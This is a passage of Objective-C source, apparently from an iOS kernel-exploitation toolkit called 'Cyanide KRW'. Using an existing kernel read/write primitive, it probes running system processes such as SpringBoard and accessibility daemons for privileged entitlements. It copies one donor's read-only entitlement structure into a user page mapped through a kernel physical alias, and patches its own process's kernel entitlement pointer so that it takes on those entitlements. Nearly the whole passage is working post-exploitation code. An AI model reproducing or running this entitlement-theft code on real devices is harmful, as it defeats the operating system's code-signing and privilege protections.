        if (KRWEntIsMappingPointer(rootVirtual, context->vaBits)) {
            krewalk_add_root(&context->walk, rootVirtual);
        }
    }
    if (rawRootPA) {
        uint64_t physicalAlias = 0;
        if (KRWEntMapPhysicalAny(context, rawRootPA, &physicalAlias, NULL)) {
            krewalk_add_root(&context->walk, physicalAlias);
        }
        uint64_t pageAlias = 0;
        if (KRWEntMapPhysical(context, rawRootPA & KRWEntTableMask,
                              &pageAlias, NULL)) {
            krewalk_add_root(&context->walk, pageAlias);
        }
    }
    if (context->walk.root_count == 0) {
        if (error) *error = @"pmap root is invalid";
        return NO;
    }
    KRWEntLog(@"pm walk roots=%u", context->walk.root_count);
    return YES;
}

static BOOL KRWEntApertureAliasForUserAddress(pid_t pid, uint64_t userAddress,
                                               uint64_t *alias,
                                               uint64_t *physical,
                                               NSString **error) {
    if (!alias) {
        if (error) *error = @"missing aperture alias output";
        return NO;
    }
    if (!krw_is_ready()) {
        if (error) *error = @"KRW is not ready";
        return NO;
    }
    KRWEntPMContext context;
    if (!KRWEntResolvePMContext(pid, &context, error)) return NO;
    uint64_t translated = 0;
    if (!KRWEntTranslate(&context, userAddress, &translated, error)) return NO;
    uint64_t pageAlias = 0;
    if (!KRWEntMapPhysicalAny(&context, translated & ~KRWEntPageMask,
                              &pageAlias, error)) {
        return NO;
    }
    *alias = pageAlias + (userAddress & KRWEntPageMask);
    if (physical) *physical = translated;
    KRWEntLog(@"aperture alias user=0x%llx -> pa=%@ alias=%@",
              userAddress, KRWEntHex(translated), KRWEntHex(*alias));
    return YES;
}

// ---------------------------------------------------------------------------
// Borrow state
// ---------------------------------------------------------------------------

static BOOL gKRWEntPatched = NO;
static KRWEntPointer gKRWEntSelfH;
static uint64_t gKRWEntOriginalRaw = 0;
static void *gKRWEntFakeBuffer = NULL;
static uint64_t gKRWEntFakeAlias = 0;
static uint64_t gKRWEntFakePhysical = 0;
static NSString *gKRWEntDonorName = nil;
static NSNumber *gKRWEntDonorPID = nil;
static NSDictionary<NSString *, id> *gKRWEntLastResult = nil;

// Resolves a process (by pid or name) to its OSEntitlements H/R and inspects
// its OSEntitlementsReadOnly entitlement keys.
static NSDictionary<NSString *, id> *KRWEntProbeProcess(NSString *name,
                                                         pid_t pid,
                                                         const char *procName,
                                                         KRWEntEntitlements *entsOut,
                                                         KRWEntChain *chainOut,
                                                         NSString **error) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    result[@"name"] = name ?: @"?";
    uint64_t proc = 0;
    if (pid > 0) {
        proc = proc_find(pid);
    } else if (procName && procName[0]) {
        proc = proc_find_by_name(procName);
    }
    if (!KRWEntIsKernelAddress(proc)) {
        result[@"running"] = @NO;
        if (error) *error = @"process not running / proc lookup failed";
        return result;
    }
    result[@"running"] = @YES;
    uint64_t procPid = 0;
    if (KRWEntRead(proc + off_proc_p_pid, &procPid, sizeof(uint32_t))) {
        result[@"pid"] = @((uint32_t)procPid);
    }
    KRWEntPointer procPtr;
    if (!KRWEntDecodePointer(proc, &procPtr)) {
        if (error) *error = @"proc pointer decode failed";
        return result;
    }
    result[@"proc"] = KRWEntHex(procPtr.canonical);
    KRWEntChain chain;
    NSString *chainError = nil;
    if (!KRWEntResolveProcChain(procPtr, &chain, &chainError)) {
        if (error) *error = chainError ?: @"proc chain failed";
        if (error && *error) result[@"error"] = *error;
        return result;
    }
    KRWEntEntitlements ents;
    memset(&ents, 0, sizeof(ents));
    NSString *entError = nil;
    if (!KRWEntFindEntitlements(&chain, &ents, &entError)) {
        if (error) *error = entError ?: @"entitlements lookup failed";
        if (error && *error) result[@"error"] = *error;
        return result;
    }
    NSDictionary *readonly = KRWEntInspectReadOnly(ents.R);
    result[@"H"] = KRWEntHex(ents.H.canonical);
    result[@"R"] = KRWEntHex(ents.R.canonical);
    result[@"readonly"] = readonly;
    result[@"csb_entitlements_offset"] = @(ents.csbEntitlementsFieldOffset);
    result[@"has_hosting_key"] = readonly[@"has_hosting_key"] ?: @NO;
    result[@"has_displayable_key"] = readonly[@"has_displayable_key"] ?: @NO;
    result[@"has_secure_mode_key"] = readonly[@"has_secure_mode_key"] ?: @NO;
    result[@"identity"] = readonly[@"identity"] ?: @"";
    if (entsOut) *entsOut = ents;
    if (chainOut) *chainOut = chain;
    return result;
}

NSDictionary<NSString *, id> *KRECyanideMinimalEntitlementProbe(void) {
    KRWEntLog(@"=== Entitlement probe (self, Cyanide KRW) begin pid=%d ===", getpid());
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (!kernel_session_ready() || !krw_is_ready()) {
        result[@"ok"] = @NO;
        result[@"error"] = @"Cyanide kernel session is not ready; run Step 1 first";
        KRWEntLog(@"probe refused: %@", result[@"error"]);
        return [result copy];
    }
    int xmlRC = 0, xmlErrno = 0;
    NSString *beforeXML = KRWEntCSOpsEntitlementsXML(getpid(), &xmlRC, &xmlErrno);
    result[@"csops_rc"] = @(xmlRC);
    result[@"csops_errno"] = @(xmlErrno);
    result[@"csops_xml_length"] = @(beforeXML.length);
    result[@"csops_xml_has_hosting"] =
        @([beforeXML containsString:KRWEntWindowHostingKey]);
    result[@"csops_xml_has_displayable"] =
        @([beforeXML containsString:KRWEntDisplayableKey]);
    result[@"csops_xml_has_secure_mode"] =
        @([beforeXML containsString:KRWEntSecureModeKey]);
    KRWEntLog(@"csops self rc=%d errno=%d xml_len=%lu hosting=%d displayable=%d secure=%d",
              xmlRC, xmlErrno, (unsigned long)beforeXML.length,
              [beforeXML containsString:KRWEntWindowHostingKey] ? 1 : 0,
              [beforeXML containsString:KRWEntDisplayableKey] ? 1 : 0,
              [beforeXML containsString:KRWEntSecureModeKey] ? 1 : 0);

    KRWEntEntitlements ents;
    memset(&ents, 0, sizeof(ents));
    NSString *probeError = nil;
    NSDictionary *selfProbe = KRWEntProbeProcess(@"self", getpid(), NULL,
                                                 &ents, NULL, &probeError);
    result[@"self"] = selfProbe;
    if (!selfProbe[@"H"] || !selfProbe[@"R"]) {
        result[@"ok"] = @NO;
        result[@"error"] = probeError ?: @"self entitlements not resolved";
        KRWEntLog(@"probe failed: %@", result[@"error"]);
        return [result copy];
    }
    result[@"ok"] = @YES;
    result[@"H"] = selfProbe[@"H"];
    result[@"R"] = selfProbe[@"R"];
    result[@"has_hosting_key"] = selfProbe[@"has_hosting_key"];
    result[@"has_displayable_key"] = selfProbe[@"has_displayable_key"];
    result[@"has_secure_mode_key"] = selfProbe[@"has_secure_mode_key"];
    result[@"self_readonly"] = selfProbe[@"readonly"];
    KRWEntLog(@"self H=%@ R=%@ csb_offset=0x%x %@",
              selfProbe[@"H"], selfProbe[@"R"],
              [selfProbe[@"csb_entitlements_offset"] unsignedIntValue],
              KRWEntKeySummary(selfProbe[@"readonly"]));
    return [result copy];
}

NSDictionary<NSString *, id> *KRECyanideMinimalBorrowEntitlements(NSString *donorName) {
    KRWEntLog(@"=== Borrow entitlements (Cyanide KRW port) begin pid=%d requested_donor=%@ ===",
              getpid(), donorName.length ? donorName : @"(auto)");
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (gKRWEntPatched) {
        KRWEntLog(@"already borrowed from donor=%@ pid=%@ alias=%@; reuse existing patch",
                  gKRWEntDonorName ?: @"?", gKRWEntDonorPID ?: @0,
                  KRWEntHex(gKRWEntFakeAlias));
        result[@"ok"] = @YES;
        result[@"already_borrowed"] = @YES;
        result[@"donor"] = gKRWEntDonorName ?: @"";
        result[@"donor_pid"] = gKRWEntDonorPID ?: @0;
        result[@"fake_readonly_alias"] = KRWEntHex(gKRWEntFakeAlias);
        return [result copy];
    }
    if (!kernel_session_ready() || !krw_is_ready()) {
        result[@"ok"] = @NO;
        result[@"error"] = @"Cyanide kernel session is not ready; run Step 1 first";
        KRWEntLog(@"borrow refused: %@", result[@"error"]);
        return [result copy];
    }
    int beforeRC = 0, beforeErrno = 0;
    NSString *beforeXML = KRWEntCSOpsEntitlementsXML(getpid(), &beforeRC, &beforeErrno);
    result[@"csops_before_length"] = @(beforeXML.length);
    result[@"csops_before_has_displayable"] =
        @([beforeXML containsString:KRWEntDisplayableKey]);

    // Self chain/H/R
    KRWEntEntitlements selfEnts;
    memset(&selfEnts, 0, sizeof(selfEnts));
    NSString *selfError = nil;
    NSDictionary *selfProbe = KRWEntProbeProcess(@"self", getpid(), NULL,
                                                 &selfEnts, NULL, &selfError);
    result[@"self"] = selfProbe;
    if (!selfEnts.valid || !selfProbe[@"H"] || !selfProbe[@"R"]) {
        result[@"ok"] = @NO;
        result[@"error"] = selfError ?: @"self entitlements not resolved";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    KRWEntLog(@"self H=%@ R=%@ rawR=%@ owner=%@ %@",
              KRWEntHex(selfEnts.H.canonical), KRWEntHex(selfEnts.R.canonical),
              KRWEntHex(selfEnts.hReadOnlyRaw), KRWEntHex(selfEnts.ownerRaw),
              KRWEntKeySummary(selfProbe[@"readonly"]));
    uint8_t selfRHead[8] = {0};
    if (!KRWEntRead(selfEnts.R.access, selfRHead, sizeof(selfRHead))) {
        result[@"ok"] = @NO;
        result[@"error"] = @"self OSEntitlementsReadOnly header read failed";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t selfOwnerRaw = *(uint64_t *)selfRHead;

    // Candidate donors. Prefer a donor with hosting + displayable + secure;
    // otherwise take the first donor with displayable + secure (SpringBoard).
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    if (donorName.length) [candidates addObject:donorName];
    for (NSString *name in @[@"assistivetouchd", @"AccessibilityUIServer",
                             @"axassetsd", @"SpringBoard", @"backboardd",
                             @"Preferences", @"assistivecontrolsd",
                             @"VoiceOver", @"SwitchControl"]) {
        if (![candidates containsObject:name]) [candidates addObject:name];
    }
    NSMutableArray<NSDictionary *> *probed = [NSMutableArray array];
    NSDictionary *fallbackProbe = nil;
    KRWEntEntitlements fallbackEnts;
    memset(&fallbackEnts, 0, sizeof(fallbackEnts));
    NSString *fallbackName = nil;
    NSNumber *fallbackPID = nil;
    NSDictionary *chosenProbe = nil;
    KRWEntEntitlements chosenEnts;
    memset(&chosenEnts, 0, sizeof(chosenEnts));
    NSString *chosenName = nil;
    NSNumber *chosenPID = nil;

    for (NSString *name in candidates) {
        if (name.length == 0) continue;
        KRWEntEntitlements donorEnts;
        memset(&donorEnts, 0, sizeof(donorEnts));
        NSString *donorError = nil;
        NSDictionary *probe = KRWEntProbeProcess(name, 0, name.UTF8String,
                                                 &donorEnts, NULL, &donorError);
        NSMutableDictionary *entry = [probe mutableCopy] ?: [NSMutableDictionary dictionary];
        entry[@"queried_name"] = name;
        [probed addObject:entry];
        if (![probe[@"running"] boolValue]) {
            KRWEntLog(@"donor %@: not running", name);
            continue;
        }
        if (!donorEnts.valid || !probe[@"H"] || !probe[@"R"]) {
            KRWEntLog(@"donor %@ pid=%@: probe failed error=%@",
                      name, probe[@"pid"] ?: @0, donorError ?: probe[@"error"] ?: @"?");
            continue;
        }
        BOOL hasHosting = [probe[@"has_hosting_key"] boolValue];
        BOOL hasDisplayable = [probe[@"has_displayable_key"] boolValue];
        BOOL hasSecure = [probe[@"has_secure_mode_key"] boolValue];
        KRWEntLog(@"donor %@ pid=%@ H=%@ R=%@ %@ has_hosting=%d has_displayable=%d has_secure=%d identity=%@",
                  name, probe[@"pid"] ?: @0, probe[@"H"], probe[@"R"],
                  KRWEntKeySummary(probe[@"readonly"]),
                  hasHosting ? 1 : 0, hasDisplayable ? 1 : 0, hasSecure ? 1 : 0,
                  probe[@"identity"] ?: @"");
        if (hasHosting && hasDisplayable && hasSecure) {
            chosenProbe = probe;
            chosenEnts = donorEnts;
            chosenName = name;
            chosenPID = probe[@"pid"];
            break;
        }
        if (hasDisplayable && hasSecure && !fallbackProbe) {
            fallbackProbe = probe;
            fallbackEnts = donorEnts;
            fallbackName = name;
            fallbackPID = probe[@"pid"];
        }
    }
    if (!chosenProbe && fallbackProbe) {
        chosenProbe = fallbackProbe;
        chosenEnts = fallbackEnts;
        chosenName = fallbackName;
        chosenPID = fallbackPID;
        KRWEntLog(@"no donor had hosting+displayable+secure; using displayable+secure donor %@ pid=%@ (hosting not borrowed; SpringBoard direct-server registration does not need the app hosting entitlement)",
                  chosenName ?: @"?", chosenPID ?: @0);
    }
    result[@"donor_probed"] = probed;
    if (!chosenProbe || !chosenEnts.valid) {
        result[@"ok"] = @NO;
        result[@"error"] = @"no running donor with displayable-context + secure-mode (or hosting) entitlements found";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    KRWEntLog(@"chosen donor %@ pid=%@ H=%@ R=%@",
              chosenName, chosenPID ?: @0,
              KRWEntHex(chosenEnts.H.canonical),
              KRWEntHex(chosenEnts.R.canonical));

    // Read donor OSEntitlementsReadOnly (0xF0 bytes).
    uint8_t donorRBytes[KRWEntReadOnlySize];
    if (!KRWEntRead(chosenEnts.R.access, donorRBytes, sizeof(donorRBytes))) {
        result[@"ok"] = @NO;
        result[@"error"] = @"donor OSEntitlementsReadOnly read failed";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t fakeOwner = (selfOwnerRaw & ~0x3ffffffffffULL) |
        (selfEnts.H.canonical & 0x3ffffffffffULL);

    // App-owned page exposed at a kernel physical-aperture alias.
    void *buffer = mmap(NULL, KRWEntPageSize * 1,
                        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (buffer == MAP_FAILED) {
        result[@"ok"] = @NO;
        result[@"error"] = [NSString stringWithFormat:
            @"mmap fake ReadOnly page failed (errno %d)", errno];
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    memset(buffer, 0, KRWEntPageSize);
    memcpy(buffer, donorRBytes, sizeof(donorRBytes));
    *(uint64_t *)buffer = fakeOwner;

    uint64_t alias = 0, physical = 0;
    NSString *aliasError = nil;
    if (!KRWEntApertureAliasForUserAddress(getpid(),
                                           (uint64_t)(uintptr_t)buffer,
                                           &alias, &physical, &aliasError)) {
        munmap(buffer, KRWEntPageSize);
        result[@"ok"] = @NO;
        result[@"error"] = [NSString stringWithFormat:
            @"aperture alias for fake ReadOnly failed: %@",
            aliasError ?: @"unknown"];
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    uint8_t verify[KRWEntReadOnlySize];
    if (!KRWEntRead(alias, verify, sizeof(verify)) ||
        memcmp(verify, buffer, sizeof(verify)) != 0) {
        munmap(buffer, KRWEntPageSize);
        result[@"ok"] = @NO;
        result[@"error"] = @"aperture alias readback mismatch";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    KRWEntLog(@"fake ReadOnly user=%p pa=%@ alias=%@ size=0x%x owner=%@ (selfH=%@)",
              buffer, KRWEntHex(physical), KRWEntHex(alias),
              (unsigned)sizeof(donorRBytes), KRWEntHex(fakeOwner),
              KRWEntHex(selfEnts.H.canonical));

    // Patch self OSEntitlements::readOnly (H+0x10) -> aperture alias.
    uint64_t fieldAddress = selfEnts.H.access + 0x10;
    uint64_t originalRaw = 0;
    if (!KRWEntRead64Raw(fieldAddress, &originalRaw)) {
        munmap(buffer, KRWEntPageSize);
        result[@"ok"] = @NO;
        result[@"error"] = @"read of H+0x10 before patch failed";
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t aliasValue = alias;
    if (krw_kwritebuf(fieldAddress, &aliasValue, sizeof(aliasValue)) !=
        KRWStatusOK) {
        munmap(buffer, KRWEntPageSize);
        result[@"ok"] = @NO;
        result[@"error"] = [NSString stringWithFormat:
            @"write of H+0x10 failed: %@", krw_last_error() ?: @"?"];
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t readback = 0;
    if (!KRWEntRead64Raw(fieldAddress, &readback) || readback != aliasValue) {
        uint64_t restore = originalRaw;
        (void)krw_kwritebuf(fieldAddress, &restore, sizeof(restore));
        munmap(buffer, KRWEntPageSize);
        result[@"ok"] = @NO;
        result[@"error"] = [NSString stringWithFormat:
            @"H+0x10 readback mismatch (got %@ expected %@)",
            KRWEntHex(readback), KRWEntHex(aliasValue)];
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }

    gKRWEntSelfH = selfEnts.H;
    gKRWEntOriginalRaw = originalRaw;
    gKRWEntFakeBuffer = buffer;
    gKRWEntFakeAlias = alias;
    gKRWEntFakePhysical = physical;
    gKRWEntDonorName = [chosenName copy];
    gKRWEntDonorPID = chosenPID ?: @0;
    gKRWEntPatched = YES;

    int afterRC = 0, afterErrno = 0;
    NSString *afterXML = KRWEntCSOpsEntitlementsXML(getpid(), &afterRC, &afterErrno);
    BOOL xmlHosting = [afterXML containsString:KRWEntWindowHostingKey];
    BOOL xmlDisplayable = [afterXML containsString:KRWEntDisplayableKey];
    BOOL xmlSecure = [afterXML containsString:KRWEntSecureModeKey];
    KRWEntLog(@"patched H+0x10 %@ -> %@; csops after rc=%d errno=%d xml_len=%lu hosting=%d displayable=%d secure=%d",
              KRWEntHex(originalRaw), KRWEntHex(alias), afterRC, afterErrno,
              (unsigned long)afterXML.length, xmlHosting ? 1 : 0,
              xmlDisplayable ? 1 : 0, xmlSecure ? 1 : 0);
    if (afterXML.length) {
        KRWEntLog(@"csops XML after prefix=%@",
                  [afterXML substringToIndex:MIN((NSUInteger)400, afterXML.length)]);
    }
    BOOL donorHasHosting = [chosenProbe[@"has_hosting_key"] boolValue];
    BOOL verifyOK = xmlDisplayable && xmlSecure &&
        (!donorHasHosting || xmlHosting);
    if (!verifyOK) {
        // Roll back rather than leaving a patch that csops does not reflect.
        uint64_t restore = originalRaw;
        (void)krw_kwritebuf(fieldAddress, &restore, sizeof(restore));
        munmap(buffer, KRWEntPageSize);
        gKRWEntFakeBuffer = NULL;
        gKRWEntFakeAlias = 0;
        gKRWEntPatched = NO;
        gKRWEntDonorName = nil;
        gKRWEntDonorPID = nil;
        result[@"ok"] = @NO;
        result[@"error"] = @"csops XML does not contain the borrowed entitlements after patch (rolled back)";
        result[@"csops_after_length"] = @(afterXML.length);
        KRWEntLog(@"borrow failed: %@", result[@"error"]);
        return [result copy];
    }
    result[@"ok"] = @YES;
    result[@"donor"] = chosenName ?: @"";
    result[@"donor_pid"] = chosenPID ?: @0;
    result[@"donor_has_hosting"] = @(donorHasHosting ? YES : NO);
    result[@"self_H"] = KRWEntHex(selfEnts.H.canonical);
    result[@"self_R"] = KRWEntHex(selfEnts.R.canonical);
    result[@"original_readonly_raw"] = KRWEntHex(originalRaw);
    result[@"fake_readonly_user"] = @((uint64_t)(uintptr_t)buffer);
    result[@"fake_readonly_alias"] = KRWEntHex(alias);
    result[@"fake_readonly_physical"] = KRWEntHex(physical);
    result[@"fake_readonly_owner"] = KRWEntHex(fakeOwner);
    result[@"csops_after_length"] = @(afterXML.length);
    result[@"csops_after_has_hosting"] = @(xmlHosting ? YES : NO);
    result[@"csops_after_has_displayable"] = @(xmlDisplayable ? YES : NO);
    result[@"csops_after_has_secure_mode"] = @(xmlSecure ? YES : NO);
    result[@"csops_after_prefix"] =
        afterXML.length ? [afterXML substringToIndex:MIN((NSUInteger)400, afterXML.length)] : @"";
    gKRWEntLastResult = [result copy];
    KRWEntLog(@"borrow SUCCESS donor=%@ pid=%@ displayable=%d secure=%d hosting=%d",
              chosenName ?: @"?", chosenPID ?: @0, xmlDisplayable ? 1 : 0,
              xmlSecure ? 1 : 0, xmlHosting ? 1 : 0);
    return [result copy];
}

NSDictionary<NSString *, id> *KRECyanideMinimalRestoreEntitlements(void) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (!gKRWEntPatched) {
        result[@"ok"] = @YES;
        result[@"was_patched"] = @NO;
        KRWEntLog(@"restore entitlements: nothing to restore (not patched)");
        return [result copy];
    }
    KRWEntLog(@"=== Restore entitlements begin: H=%@ original=%@ alias=%@ ===",
              KRWEntHex(gKRWEntSelfH.canonical), KRWEntHex(gKRWEntOriginalRaw),
              KRWEntHex(gKRWEntFakeAlias));
    if (!krw_is_ready()) {
        result[@"ok"] = @NO;
        result[@"was_patched"] = @YES;
        result[@"error"] = @"KRW is not ready; cannot restore entitlements (fake page kept mapped)";
        KRWEntLog(@"restore failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t fieldAddress = gKRWEntSelfH.access + 0x10;
    uint64_t original = gKRWEntOriginalRaw;
    if (krw_kwritebuf(fieldAddress, &original, sizeof(original)) !=
        KRWStatusOK) {
        result[@"ok"] = @NO;
        result[@"was_patched"] = @YES;
        result[@"error"] = [NSString stringWithFormat:
            @"restore H+0x10 write failed: %@", krw_last_error() ?: @"?"];
        KRWEntLog(@"restore failed: %@", result[@"error"]);
        return [result copy];
    }
    uint64_t readback = 0;
    if (!KRWEntRead64Raw(fieldAddress, &readback) || readback != original) {
        result[@"ok"] = @NO;
        result[@"was_patched"] = @YES;
        result[@"error"] = @"restore H+0x10 readback mismatch (fake page kept mapped)";
        KRWEntLog(@"restore failed: %@", result[@"error"]);
        return [result copy];
    }
    if (gKRWEntFakeBuffer) {
        munmap(gKRWEntFakeBuffer, KRWEntPageSize);
        gKRWEntFakeBuffer = NULL;
    }
    gKRWEntFakeAlias = 0;
    gKRWEntFakePhysical = 0;
    gKRWEntOriginalRaw = 0;
    gKRWEntPatched = NO;
    gKRWEntDonorName = nil;
    gKRWEntDonorPID = nil;
    gKRWEntLastResult = nil;
    int afterRC = 0, afterErrno = 0;
    NSString *afterXML = KRWEntCSOpsEntitlementsXML(getpid(), &afterRC, &afterErrno);
    KRWEntLog(@"restored H+0x10 to %@; csops rc=%d errno=%d xml_len=%lu displayable=%d",
              KRWEntHex(original), afterRC, afterErrno,
              (unsigned long)afterXML.length,
              [afterXML containsString:KRWEntDisplayableKey] ? 1 : 0);
    result[@"ok"] = @YES;
    result[@"was_patched"] = @YES;
    result[@"restored_raw"] = KRWEntHex(original);
    result[@"csops_after_length"] = @(afterXML.length);
    result[@"csops_after_has_displayable"] =
        @([afterXML containsString:KRWEntDisplayableKey]);
    return [result copy];
}

NSDictionary<NSString *, id> *KRECyanideMinimalBorrowStatus(void) {
    return @{
        @"patched": @(gKRWEntPatched ? YES : NO),
        @"donor": gKRWEntDonorName ?: @"",
        @"donor_pid": gKRWEntDonorPID ?: @0,
        @"self_H": gKRWEntPatched ? KRWEntHex(gKRWEntSelfH.canonical) : @"",
        @"original_readonly_raw": gKRWEntPatched ? KRWEntHex(gKRWEntOriginalRaw) : @"",
        @"fake_readonly_alias": gKRWEntPatched ? KRWEntHex(gKRWEntFakeAlias) : @"",
        @"fake_readonly_physical": gKRWEntPatched ? KRWEntHex(gKRWEntFakePhysical) : @"",
        @"last_result": gKRWEntLastResult ?: @{},
    };
}
